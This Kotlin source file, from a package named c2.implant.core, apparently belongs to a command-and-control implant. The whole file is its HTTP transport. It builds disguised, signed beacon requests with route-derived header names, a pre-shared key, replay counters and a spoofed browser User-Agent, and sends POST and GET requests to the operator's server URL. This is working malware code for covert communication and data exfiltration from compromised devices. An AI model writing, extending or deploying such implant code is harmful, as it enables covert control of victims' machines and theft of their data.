package com.c2.implant.core

import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.toRequestBody
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicLong

class HttpClient(
    private val cfg: ImplantConfig,
    private val routes: RouteDeriver,
    val counter: AtomicLong = AtomicLong(System.currentTimeMillis())
) {
    private val client: OkHttpClient

    init {
        client = OkHttpClient.Builder()
            .connectTimeout(20, TimeUnit.SECONDS)
            .readTimeout(30, TimeUnit.SECONDS)
            .writeTimeout(30, TimeUnit.SECONDS)
            .retryOnConnectionFailure(true)
            .followRedirects(false)
            .build()
    }

    private fun buildHeaders(method: String, path: String,
                             body: ByteArray): Headers {
        val c = counter.incrementAndGet()
        val ts = (System.currentTimeMillis() / 1000).toString()
        val ctr = c.toString()
        val sig = DeviceAuth.sign(cfg.psk, cfg.deviceId, method, path,
            ts, ctr, body)
        val sealed = DeviceAuth.sealedSenderId(cfg.psk, cfg.deviceId, c)
        return Headers.Builder()
            .add(routes.header("device_id"), cfg.deviceId)
            .add(routes.header("psk"), cfg.psk)
            .add(routes.header("timestamp"), ts)
            .add(routes.header("counter"), ctr)
            .add(routes.header("signature"), sig)
            .add(routes.header("sealed_id"), sealed)
            .add(routes.header("protocol"), "4")
            .add("Content-Type", "application/json")
            .add("User-Agent", "Mozilla/5.0")
            .build()
    }

    fun post(pathLogical: String, body: ByteArray): Response {
        val path = routes.route(pathLogical)
        val headers = buildHeaders("POST", path, body)
        val req = Request.Builder()
            .url(cfg.serverUrl + path)
            .headers(headers)
            .post(body.toRequestBody("application/json".toMediaType()))
            .build()
        return client.newCall(req).execute()
    }

    fun get(pathLogical: String): Response {
        val path = routes.route(pathLogical)
        val headers = buildHeaders("GET", path, ByteArray(0))
        val req = Request.Builder()
            .url(cfg.serverUrl + path)
            .headers(headers)
            .get()
            .build()
        return client.newCall(req).execute()
    }
}